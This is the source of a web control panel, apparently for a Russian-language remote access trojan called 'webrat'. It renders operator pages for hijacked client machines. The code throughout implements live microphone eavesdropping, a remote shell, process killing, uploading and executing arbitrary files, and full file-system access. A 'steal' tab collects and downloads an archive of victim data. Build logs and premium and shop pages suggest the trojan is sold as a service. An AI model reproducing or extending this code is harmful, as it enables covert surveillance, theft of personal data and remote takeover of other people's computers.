  if (!list.length) {
    mdev.innerHTML = '<option value="">' + (err || 'микрофон не найден') + '</option>';
    return;
  }
  for (const n of list) {
    const o = document.createElement('option');
    o.value = n;
    o.textContent = n;
    mdev.appendChild(o);
  }
}

function makeCtx() {
  const C = window.AudioContext || window.webkitAudioContext;
  try { return new C({ sampleRate: RATE, latencyHint: 'interactive' }); }
  catch { try { return new C({ latencyHint: 'interactive' }); } catch { return new C(); } }
}

function meter(i16) {
  let p = 0;
  for (let i = 0; i < i16.length; i += 8) {
    const v = Math.abs(i16[i]);
    if (v > p) p = v;
  }
  mlevel.style.width = Math.min(100, Math.round((p / 32768) * 220)) + '%';
}

function enqueue(buf, n) {
  if (!actx || !n) return;
  const i16 = new Int16Array(buf.buffer, buf.byteOffset, n);
  const ab = actx.createBuffer(1, n, RATE);
  ab.getChannelData(0).set(Float32Array.from(i16, (v) => v / 32768));
  const src = actx.createBufferSource();
  src.buffer = ab;
  src.connect(actx.destination);
  const now = actx.currentTime;
  if (nextTime < now + 0.02) nextTime = now + TARGET;
  else if (nextTime - now > MAXAHEAD) nextTime = now + TARGET;
  src.start(nextTime);
  nextTime += ab.duration;
  playing.add(src);
  src.onended = () => playing.delete(src);
  meter(i16);
}

async function pump() {
  if (!mlive) return;
  const ctl = new AbortController();
  aborted = ctl;
  try {
    const r = await fetch(api('/audio?t=' + Date.now()), { signal: ctl.signal, cache: 'no-store' });
    const rd = r.body.getReader();
    let rest = new Uint8Array(0);
    while (mlive) {
      const { value, done } = await rd.read();
      if (done) break;
      let all = value;
      if (rest.length) {
        all = new Uint8Array(rest.length + value.length);
        all.set(rest);
        all.set(value, rest.length);
      }
      const even = all.length & ~1;
      if (even) {
        const src = (all.byteOffset & 1) ? all.slice(0, even) : all;
        enqueue(src, even >> 1);
      }
      rest = all.slice(even);
    }
  } catch {}
  if (mlive) setTimeout(pump, 250);
}

async function mset(on) {
  if (on === mlive) return;
  mlive = on;
  mplay.textContent = on ? 'стоп' : 'слушать';
  mplay.classList.toggle('pri', !on);
  if (on) {
    const j = await cmd('mic', '', 'start|' + mdev.value);
    if (!j.ok) {
      mlive = false;
      mplay.textContent = 'слушать';
      mplay.classList.add('pri');
      mstate.textContent = j.data || 'ошибка';
      if (/подождите|качается/.test(j.data || '')) {
        mwait('ffmpeg ещё качается, подождите…');
        clearTimeout(mTimer);
        mTimer = setTimeout(() => { if (!mlive) mset(true); }, 3000);
      }
      return;
    }
    try { actx = makeCtx(); } catch (e) {
      mlive = false;
      mplay.textContent = 'слушать';
      mplay.classList.add('pri');
      mstate.textContent = 'аудио недоступно';
      return;
    }
    try { await actx.resume(); } catch {}
    nextTime = 0;
    mstate.textContent = 'в эфире';
    pump();
  } else {
    cmd('mic', '', 'stop');
    mstate.textContent = 'выкл';
    mlevel.style.width = '0';
    try { if (aborted) aborted.abort(); } catch {}
    aborted = null;
    for (const s of playing) { try { s.stop(); } catch {} }
    playing.clear();
    if (actx) { try { actx.close(); } catch {} actx = null; }
  }
}

mplay.onclick = () => mset(!mlive);
mfill();` : ''}
${tab === 'proc' ? `
const plist = document.getElementById('plist');
const pmenu = document.getElementById('pmenu');
const pq = document.getElementById('pq');
const prc = document.getElementById('prc');
let procs = [], psel = null;

function pclose() { pmenu.hidden = true; }

function pmenuOpen(x, y, p) {
  pmenu.innerHTML = '';
  const add = (label, fn, dg) => {
    const b = document.createElement('button');
    b.className = 'ctx-i' + (dg ? ' dg' : '');
    b.textContent = label;
    b.onclick = (e) => { e.stopPropagation(); pclose(); fn(); };
    pmenu.appendChild(b);
  };
  if (p.path) add('открыть расположение', () => reveal(p));
  add('закрыть процесс', () => pkill(p), true);
  add('копировать pid', () => navigator.clipboard.writeText(String(p.pid)).catch(() => {}));
  add('копировать путь', () => navigator.clipboard.writeText(p.path || '').catch(() => {}));
  pmenu.hidden = false;
  pmenu.style.left = Math.min(x, innerWidth - pmenu.offsetWidth - 8) + 'px';
  pmenu.style.top = Math.min(y, innerHeight - pmenu.offsetHeight - 8) + 'px';
}

function reveal(p) {
  const dir = p.path.replace(/[\\\\/][^\\\\/]*$/, '');
  const name = p.path.slice(p.path.lastIndexOf('\\\\') + 1);
  location.href = '/app/client/' + encodeURIComponent(ID) + '?tab=fm&path=' + encodeURIComponent(dir) + '&sel=' + encodeURIComponent(name);
}

async function pkill(p) {
  if (!confirm('Закрыть ' + p.name + ' (pid ' + p.pid + ')?')) return;
  const j = await cmd('kill', String(p.pid));
  if (!j.ok) alert(j.data || 'не удалось');
  pload();
}

function draw() {
  const q = pq.value.trim().toLowerCase();
  const shown = procs.filter((p) => !q || p.name.toLowerCase().includes(q) || String(p.pid).includes(q));
  prc.textContent = shown.length;
  plist.innerHTML = '';
  if (!shown.length) { plist.textContent = procs.length ? 'ничего не найдено' : 'список пуст'; return; }
  for (const p of shown) {
    const row = document.createElement('div');
    row.className = 'pr-row' + (p.own ? ' own' : '');
    const ic = document.createElement('img');
    ic.className = 'pr-ico';
    ic.src = p.icon ? 'data:image/png;base64,' + p.icon : DEF_ICO;
    const pid = document.createElement('span');
    pid.className = 'pr-pid';
    pid.textContent = p.pid;
    const nm = document.createElement('span');
    nm.className = 'pr-name';
    nm.textContent = p.name + (p.own ? ' (агент)' : '');
    const pt = document.createElement('span');
    pt.className = 'pr-path';
    pt.textContent = p.path || '—';
    pt.title = p.path || '';
    row.append(ic, pid, nm, pt);
    row.onclick = () => {
      if (psel) psel.classList.remove('sel');
      psel = row;
      row.classList.add('sel');
    };
    row.ondblclick = () => { if (p.path) reveal(p); };
    row.oncontextmenu = (e) => {
      e.preventDefault();
      row.click();
      pmenuOpen(e.clientX, e.clientY, p);
    };
    plist.appendChild(row);
  }
}

async function pload() {
  plist.textContent = 'загрузка…';
  const j = await cmd('ps', '');
  let list = [];
  try { list = JSON.parse(j.data); } catch {
    plist.textContent = j.data || 'не удалось получить список';
    return;
  }
  procs = list;
  draw();
}

document.addEventListener('click', (e) => { if (!pmenu.contains(e.target)) pclose(); });
document.addEventListener('keydown', (e) => { if (e.key === 'Escape') pclose(); });
pq.oninput = draw;
document.getElementById('prf').onclick = pload;
pload();` : ''}
${tab === 'sh' ? `
const shOut = document.getElementById('out');
const shInput = document.getElementById('cmd');

async function run() {
  const c = shInput.value.trim();
  if (!c) return;
  shOut.textContent += '\\n> ' + c + '\\n';
  shInput.value = '';
  const j = await cmd('shell', c);
  shOut.textContent += (j.data || '') + '\\n';
  shOut.scrollTop = shOut.scrollHeight;
}

document.getElementById('run').onclick = run;
shInput.addEventListener('keydown', (e) => { if (e.key === 'Enter') run(); });` : ''}
${tab === 'steal' ? `
const sgo = document.getElementById('sgo');
const sstop = document.getElementById('sstop');
const sref = document.getElementById('sref');
const sdl = document.getElementById('sdl');
const sstate = document.getElementById('sstate');
const sout = document.getElementById('sout');
const sprog = document.getElementById('sprog');
const sfill = sprog.firstElementChild;

const SK_KEY = 'webrat.steal.' + ID;
const SK_STALL = 90000;   // столько без новых байт — считаем обрывом
const SK_MAX = 3600000;   // потолок на одну попытку, продлевается при прогрессе
let skTimer = null, skStart = 0, skLast = 0, skBusy = false;
let skGot = 0, skGotAt = 0, skSpeed = 0;

function skSave() {
  try { sessionStorage.setItem(SK_KEY, JSON.stringify({ start: skStart, busy: skBusy })); } catch {}
}

function skClear() {
  try { sessionStorage.removeItem(SK_KEY); } catch {}
}

function skLog(s, cls) {
  const d = new Date();
  const el = document.createElement('div');
  if (cls) el.className = cls;
  el.textContent = '[' + String(d.getHours()).padStart(2, '0') + ':' +
    String(d.getMinutes()).padStart(2, '0') + ':' +
    String(d.getSeconds()).padStart(2, '0') + '] ' + s;
  sout.appendChild(el);
  sout.scrollTop = sout.scrollHeight;
}

function skProg(on, pct) {
  sprog.classList.toggle('on', !!on);
  sfill.style.width = on ? Math.max(4, Math.min(100, pct)) + '%' : '0';
}

function skIdle() {
  clearTimeout(skTimer);
  skTimer = null;
  skBusy = false;
  sgo.disabled = false;
  sstop.disabled = true;
  skProg(false);
  skClear();
}

function skFail(msg) {
  skIdle();
  sstate.textContent = 'ошибка';
  skLog(msg, 'er');
  sdl.hidden = true;
}

function skRun() {
  skBusy = true;
  sgo.disabled = true;
  sstop.disabled = false;
  sdl.hidden = true;
  sstate.textContent = 'сбор…';
  skSave();
  clearTimeout(skTimer);
  skTimer = setTimeout(skPoll, 500);
}

function apply(j) {
  const st = j && j.state;

  if (st === 'run') {
    if (!skBusy) return;
    const got = Number(j.got) || 0;
    const tot = Number(j.total) || 0;
    if (got > skGot) {
      const dt = Math.max(1, Date.now() - skGotAt) / 1000;
      skSpeed = (got - skGot) / dt;
      skGot = got;
      skGotAt = Date.now();
    }
    if (tot > 0) {
      const sp = skSpeed > 0 ? ' · ' + (skSpeed / 1048576).toFixed(1) + ' мб/с' : '';
      sstate.textContent = 'загрузка ' + (got / 1048576).toFixed(1) + ' / ' + (tot / 1048576).toFixed(1) + ' мб' + sp;
      skProg(true, 6 + Math.min(100, (got / tot) * 100) * 0.94);
    } else {
      sstate.textContent = 'сбор…';
      skProg(true, 6 + ((Date.now() - skStart) / 300000) * 60);
    }
    sdl.hidden = true;
    return;
  }

  if (st === 'ready') {
    skIdle();
    const mb = (Number(j.size) || 0) / 1048576;
    sstate.textContent = mb.toFixed(2) + ' мб';
    skLog('готово, архив ' + mb.toFixed(2) + ' мб', 'ok');
    sdl.hidden = false;
    sdl.href = api('/steal/file?t=' + Date.now());
    return;
  }

  if (st === 'error') {
    skFail(j.msg || 'клиент вернул ошибку');
    return;
  }

  if (skBusy) {
    sstate.textContent = 'ожидание';
    if (Date.now() - skStart > 15000) skFail('клиент не начал сбор — офлайн или старая версия');
    return;
  }

  skIdle();
  sstate.textContent = 'нет данных';
}

async function skGet() {
  try {
    const r = await fetch(api('/steal?t=' + Date.now()));
    if (!r.ok) return null;
    return await r.json().catch(() => null);
  } catch {
    return null;
  }
}

// перед ошибкой всегда смотрим состояние: архив мог дойти, пока висел таймер
async function skOver(msg) {
  const j = await skGet();
  if (j && (j.state === 'ready' || j.state === 'error')) return apply(j);
  if (j && j.state === 'run') {
    skLog('загрузка ещё идёт, продолжаю следить', 'dm');
    skStart = Date.now();
    skGotAt = Date.now();
    clearTimeout(skTimer);
    skTimer = setTimeout(skPoll, 2000);
    return;
  }
  skFail(msg + ' — жми «обновить», сбор мог ещё идти');
}

function skPoll() {
  clearTimeout(skTimer);
  if (!skBusy) return;
  if (Date.now() - skStart > SK_MAX) return skOver('ожидание затянулось');
  if (Date.now() - skGotAt > SK_STALL) return skOver('клиент не передаёт данные ' + Math.round(SK_STALL / 1000) + ' с');

  fetch(api('/steal?t=' + Date.now()))
    .then((r) => r.json().catch(() => null).then((j) => ({ r, j })))
    .then(({ r, j }) => {
      if (!skBusy) return;
      if (!r.ok || !j) return skOver('сервер ответил ' + r.status + (j && j.error ? ': ' + j.error : ''));
      skLast = Date.now();
      apply(j);
      if (skBusy) skTimer = setTimeout(skPoll, 1500);
    })
    .catch(() => {
      if (!skBusy) return;
      if (Date.now() - skLast < SK_STALL) skTimer = setTimeout(skPoll, 3000);
      else skOver('сеть недоступна');
    });
}

sgo.onclick = async () => {
  if (!online) return skFail('клиент офлайн — собрать нельзя');
  if (skBusy) return;
  skStart = skLast = skGotAt = Date.now();
  skGot = 0;
  skSpeed = 0;
  skBusy = true;
  sgo.disabled = true;
  sstop.disabled = false;
  sdl.hidden = true;
  sstate.textContent = 'запуск…';
  skLog('запуск сбора…');
  try {
    const r = await fetch(api('/steal'), { method: 'POST' });
    if (!r.ok) { skFail('не удалось запустить, сервер ответил ' + r.status); return; }
    skLog('клиент начал сбор');
  } catch {
    skFail('сеть недоступна');
    return;
  }
  if (skBusy) { skSave(); skTimer = setTimeout(skPoll, 1200); }
};

sstop.onclick = () => {
  skIdle();
  sstate.textContent = 'остановлено';
  skLog('опрос остановлен, сбор на клиенте идёт дальше', 'dm');
};

sref.onclick = async () => {
  if (skBusy) { skGotAt = Date.now(); return; }
  const j = await skGet();
  if (j) return apply(j);
  skFail('сервер не ответил');
};

sdl.onclick = () => {
  skLog('скачивание…', 'dm');
  setTimeout(() => {
    sstate.textContent = 'скачано';
    sdl.hidden = true;
    skLog('архив удалён с сервера', 'dm');
  }, 3000);
};

async function skResume() {
  let saved = null;
  try { saved = JSON.parse(sessionStorage.getItem(SK_KEY) || 'null'); } catch {}

  const j = await skGet();
  if (j && (j.state === 'ready' || j.state === 'error')) return apply(j);

  if (j && j.state === 'run') {
    skStart = saved && saved.busy ? Number(saved.start) || Date.now() : Date.now();
    skLast = skGotAt = Date.now();
    skGot = Number(j.got) || 0;
    skLog(saved && saved.busy ? 'продолжаю следить за сбором' : 'сбор уже идёт, подключаюсь', 'dm');
    skRun();
    return;
  }

  if (saved && saved.busy) {
    skLog('сбор прервался — запускаю заново', 'dm');
    skStart = Date.now();
    sgo.click();
    return;
  }

  if (j) apply(j);
}

if (!online) {
  sstate.textContent = 'офлайн';
  skLog('клиент офлайн — собрать нельзя, но ранее собранный архив можно скачать', 'er');
  skResume();
} else {
  skResume();
}` : ''}
${tab === 'fun' ? `
const funOut = (id, s) => { const el = document.getElementById(id); if (el) el.textContent = s; };

const xfile = document.getElementById('xfile');
let xData = '', xName = '';
document.getElementById('xbrowse').onclick = () => xfile.click();
xfile.onchange = () => {
  const f = xfile.files[0];
  if (!f) return;
  if (f.size > 11 * 1024 * 1024) { xData = ''; return funOut('xout', 'файл больше 11 мб'); }
  const r = new FileReader();
  r.onload = () => {
    xData = String(r.result).split(',')[1] || '';
    xName = f.name;
    funOut('xout', f.name + ' · ' + Math.round(f.size / 1024) + ' кб');
  };
  r.readAsDataURL(f);
};
document.getElementById('xgo').onclick = async () => {
  if (!xData) return funOut('xout', 'сначала выбери файл');
  funOut('xout', 'загружаю…');
  const j = await cmd('exec', xName, xData);
  funOut('xout', j.ok ? j.data : (j.data || 'не удалось'));
};

const wfile = document.getElementById('wfile');
let wallData = '';
wfile.onchange = () => {
  const f = wfile.files[0];
  if (!f) return;
  const r = new FileReader();
  r.onload = () => {
    wallData = String(r.result).split(',')[1] || '';
    funOut('wout', f.name + ' · ' + Math.round(f.size / 1024) + ' кб');
  };
  r.readAsDataURL(f);
};
document.getElementById('wgo').onclick = async () => {
  if (!wallData) return funOut('wout', 'сначала выбери картинку');
  funOut('wout', 'ставлю…');
  const j = await cmd('wall', (wfile.files[0] || {}).name || 'wall', wallData);
  funOut('wout', j.ok ? j.data : (j.data || 'не удалось'));
};

document.getElementById('ugo').onclick = async () => {
  const u = document.getElementById('uurl').value.trim();
  if (!u) return funOut('uout', 'нужна ссылка');
  funOut('uout', 'открываю…');
  const j = await cmd('url', u);
  funOut('uout', j.ok ? j.data : (j.data || 'не удалось'));
};

document.getElementById('mgo').onclick = async () => {
  if (!document.getElementById('mtext').value.trim()) return funOut('mout', 'нужен текст');
  funOut('mout', 'показано, ждём нажатия…');
  const j = await cmd('msg', JSON.stringify({
    text: document.getElementById('mtext').value,
    title: document.getElementById('mtitle').value,
    buttons: document.getElementById('mbtn').value,
    icon: document.getElementById('mico').value
  }));
  funOut('mout', j.ok ? ('нажато: ' + j.data) : (j.data || 'не удалось'));
};

const vol = async (dir) => {
  const j = await cmd('volume', dir, document.getElementById('lcount').value);
  funOut('oout', j.ok ? j.data : (j.data || 'не удалось'));
};
document.getElementById('lup').onclick = () => vol('up');
document.getElementById('ldown').onclick = () => vol('down');
document.getElementById('lmute').onclick = () => vol('mute');

document.getElementById('ogoff').onclick = async () => {
  const j = await cmd('monitor', '');
  funOut('oout', j.ok ? j.data : (j.data || 'не удалось'));
};
document.getElementById('oswap').onclick = async () => {
  const j = await cmd('swap', '');
  funOut('oout', j.ok ? j.data : (j.data || 'не удалось'));
};
document.getElementById('oicons').onclick = async () => {
  const j = await cmd('icons', '');
  funOut('oout', j.ok ? j.data : (j.data || 'не удалось'));
};

document.getElementById('cgo').onclick = async () => {
  const t = document.getElementById('ctext').value;
  if (!t.trim()) return funOut('cout', 'нужен текст');
  const j = await cmd('clip', t);
  funOut('cout', j.ok ? j.data : (j.data || 'не удалось'));
};` : ''}
${tab === 'fm' ? `
const pathIn = document.getElementById('path');
const list = document.getElementById('list');
const menu = document.getElementById('menu');
const picker = document.getElementById('file');
const qs = new URLSearchParams(location.search);
let cur = qs.get('path') || pathIn.value;
const wantSel = qs.get('sel') || '';
let sel = null;

const trimSlash = (s) => s.replace(/[\\\\/]+$/, '');
function join(base, name) {
  if (name === '..') return base.replace(/[\\\\/][^\\\\/]*$/, '') || 'C:\\\\';
  return trimSlash(base) + '\\\\' + name;
}
const full = (name) => join(cur, name);
const kb = (n) => n < 1024 ? n + ' б' : n < 1048576 ? Math.round(n / 1024) + ' кб' : (n / 1048576).toFixed(1) + ' мб';

function closeMenu() { menu.hidden = true; }

function openMenu(x, y, it) {
  menu.innerHTML = '';
  const add = (label, fn, dg) => {
    const b = document.createElement('button');
    b.className = 'ctx-i' + (dg ? ' dg' : '');
    b.textContent = label;
    b.onclick = (e) => { e.stopPropagation(); closeMenu(); fn(); };
    menu.appendChild(b);
  };
  if (it) {
    if (it.dir) {
      add('открыть', () => load(full(it.name)));
      add('скачать папку', () => downloadFolder(it));
    } else {
      add('скачать файл', () => download(it));
    }
    add('переименовать', () => rename(it));
    add('копировать путь', () => navigator.clipboard.writeText(full(it.name)).catch(() => {}));
    if (!it.dir) add('свойства', () => alert(it.name + '\\n' + kb(it.size) + '\\n' + new Date(it.mtime).toLocaleString()));
    add('удалить', () => del(it), true);
    add('— создать файл', createFile);
    add('— создать папку', createDir);
  } else {
    add('создать файл', createFile);
    add('создать папку', createDir);
    add('загрузить файлы', () => picker.click());
    add('обновить', () => load(cur));
    add('вверх', () => load(join(cur, '..')));
  }
  menu.hidden = false;
  menu.style.left = Math.min(x, innerWidth - menu.offsetWidth - 8) + 'px';
  menu.style.top = Math.min(y, innerHeight - menu.offsetHeight - 8) + 'px';
}

function saveBlob(blob, name) {
  const a = document.createElement('a');
  const u = URL.createObjectURL(blob);
  a.href = u;
  a.download = name;
  document.body.appendChild(a);
  a.click();
  a.remove();
  setTimeout(() => URL.revokeObjectURL(u), 5000);
}

async function download(it) {
  const r = await fetch(api('/file?path=' + encodeURIComponent(full(it.name))));
  if (!r.ok) {
    const j = await r.json().catch(() => ({}));
    return alert(j.error || 'не удалось скачать');
  }
  saveBlob(await r.blob(), it.name);
}

async function downloadFolder(it) {
  const r = await fetch(api('/folder?path=' + encodeURIComponent(full(it.name))));
  if (!r.ok) {
    const j = await r.json().catch(() => ({}));
    return alert(j.error || 'не удалось скачать папку');
  }
  saveBlob(await r.blob(), it.name + '.zip');
}

async function createFile() {
  const n = prompt('имя нового файла', 'новый.txt');
  if (!n) return;
  const j = await cmd('touch', full(n.trim()));
  if (!j.ok) alert(j.data || 'ошибка');
  load(cur);
}

async function createDir() {
  const n = prompt('имя новой папки', 'новая папка');
  if (!n) return;
  const j = await cmd('mkdir', full(n.trim()));
  if (!j.ok) alert(j.data || 'ошибка');
  load(cur);
}

async function rename(it) {
  const n = prompt('новое имя', it.name);
  if (!n || n === it.name) return;
  const j = await cmd('mv', full(it.name), join(cur, n));
  if (!j.ok) alert(j.data || 'ошибка');
  load(cur);
}

async function del(it) {
  if (!confirm('удалить «' + it.name + '»?')) return;
  const j = await cmd('rm', full(it.name));
  if (!j.ok) alert(j.data || 'ошибка');
  load(cur);
}

async function load(p) {
  cur = p;
  pathIn.value = p;
  sel = null;
  list.textContent = 'загрузка…';
  const r = await fetch(api('/files?path=' + encodeURIComponent(p)));
  const j = await r.json().catch(() => ({ ok: false, error: 'ошибка сети' }));
  list.innerHTML = '';
  if (!j.ok) { list.textContent = j.error || 'не удалось прочитать'; return; }

  if (j.items.length === 0) {
    const e = document.createElement('div');
    e.className = 'fm-empty';
    e.textContent = 'папка пуста — ПКМ для создания файла';
    list.appendChild(e);
  }

  for (const it of j.items) {
    const row = document.createElement('div');
    row.className = 'fm-row';

    const ico = document.createElement('span');
    ico.className = 'fm-ico';
    ico.innerHTML = fmIconJs(it.name, it.dir);

    const nm = document.createElement('span');
    nm.className = 'fm-name';
    nm.textContent = it.name;

    const sz = document.createElement('span');
    sz.className = 'fm-size';
    sz.textContent = it.dir ? '' : kb(it.size);

    const tm = document.createElement('span');
    tm.className = 'fm-time';
    tm.textContent = new Date(it.mtime).toLocaleDateString();

    row.append(ico, nm, sz, tm);

    row.onclick = () => {
      if (sel) sel.classList.remove('sel');
      sel = row;
      row.classList.add('sel');
    };
    row.ondblclick = () => {
      if (it.dir) load(full(it.name));
      else download(it);
    };
    row.oncontextmenu = (e) => {
      e.preventDefault();
      row.click();
      openMenu(e.clientX, e.clientY, it);
    };

    list.appendChild(row);
  }
}

list.oncontextmenu = (e) => {
  if (e.target.closest('.fm-row')) return;
  e.preventDefault();
  openMenu(e.clientX, e.clientY, null);
};

document.addEventListener('click', (e) => { if (!menu.contains(e.target)) closeMenu(); });
document.addEventListener('keydown', (e) => { if (e.key === 'Escape') closeMenu(); });

picker.onchange = async () => {
  const files = picker.files;
  if (!files.length) return;
  for (const f of files) {
    await fetch(api('/file?path=' + encodeURIComponent(join(cur, f.name))), { method: 'POST', body: f });
  }
  picker.value = '';
  load(cur);
};

document.getElementById('go').onclick = () => load(pathIn.value);
document.getElementById('up').onclick = () => load(join(cur, '..'));
pathIn.onkeydown = (e) => { if (e.key === 'Enter') load(pathIn.value); };

load(cur).then(() => {
  if (!wantSel) return;
  const row = [...list.querySelectorAll('.fm-row')]
    .find((r) => r.querySelector('.fm-name')?.textContent === wantSel);
  if (row) { row.click(); row.scrollIntoView({ block: 'center' }); }
});` : ''}
</script></body></html>`;
}

const LOG_KINDS = {
  connect: ['подключение', '#4ade80'],
  reconnect: ['переподключение', '#4da3ff'],
  offline: ['офлайн', '#8a8a8a'],
  disconnect: ['снят', '#fb923c'],
  uninstall: ['удалён', '#ef4444'],
  error: ['ошибка', '#ef4444'],
  build: ['сборка', '#a78bfa'],
  user: ['аккаунт', '#facc15']
};

const LOG_GROUPS = { all: null, in: ['connect', 'reconnect'], out: ['offline', 'disconnect', 'uninstall'], err: ['error'] };

function logsPage(user, list) {
  const shown = list.slice(0, 500);

  const rows = shown.map((e) => {
    const [label, color] = LOG_KINDS[e.kind] || [e.kind || '?', '#8a8a8a'];
    const t = new Date(e.at);
    return `<tr class="row" data-kind="${esc(e.kind)}">
<td class="lg-time">${esc(t.toLocaleDateString() + ' ' + t.toLocaleTimeString())}</td>
<td><span class="lg-kind" style="color:${color};border-color:${color}">${esc(label)}</span></td>
<td>${esc(e.host || '—')}</td><td>${esc(e.user || '—')}</td><td>${esc(e.ip || '—')}</td>
<td>${esc(e.owner || '—')}</td><td class="lg-d">${esc(e.detail || '')}</td></tr>`;
  }).join('');

  const body = shown.length
    ? `<div class="filters">
<button class="seg active" data-g="all">все</button>
<button class="seg" data-g="in">подключения</button>
<button class="seg" data-g="out">отключения</button>
<button class="seg" data-g="err">ошибки</button>
</div>
<table><thead><tr><th>время</th><th>событие</th><th>host</th><th>user</th><th>ip</th><th>владелец</th><th>детали</th></tr></thead><tbody>${rows}</tbody></table>`
    : `<div class="empty"><div class="empty-i">0</div><h3>событий нет</h3>
<p>Как только клиент подключится, здесь появится запись.</p></div>`;

  return head('логи', user.accent, user.snow !== false) + `<body><div class="app">${sidebar(user, 'logs')}<main>
<header class="top"><span class="pill">событий: ${list.length}</span></header>
<div class="content">
<div class="bar"><h2>логи</h2><button class="btn" onclick="location.reload()">обновить</button></div>
${body}</div></main></div>${user.premium ? '' : paywall()}${user.snow !== false ? SNOW : ''}
<script>
const rows = [...document.querySelectorAll('tbody tr.row')];
const segs = [...document.querySelectorAll('.seg')];
const GROUPS = ${JSON.stringify(LOG_GROUPS)};
let g = 'all';

function apply() {
  const kinds = GROUPS[g];
  for (const r of rows) r.hidden = !!kinds && !kinds.includes(r.dataset.kind);
}

for (const b of segs) {
  b.onclick = () => {
    g = b.dataset.g;
    for (const x of segs) x.classList.toggle('active', x === b);
    apply();
  };
}

let n = ${shown.length};
setInterval(async () => {
  try {
    const r = await fetch('/api/logs');
    if (!r.ok) return;
    const j = await r.json();
    if (typeof j.n === 'number' && j.n !== n) location.reload();
  } catch {}
}, 5000);
</script></body></html>`;
}

module.exports = { authPage, appPage, aboutPage, builderPage, settingsPage, usersPage, clientPage, logsPage, shopPage, statusPage };
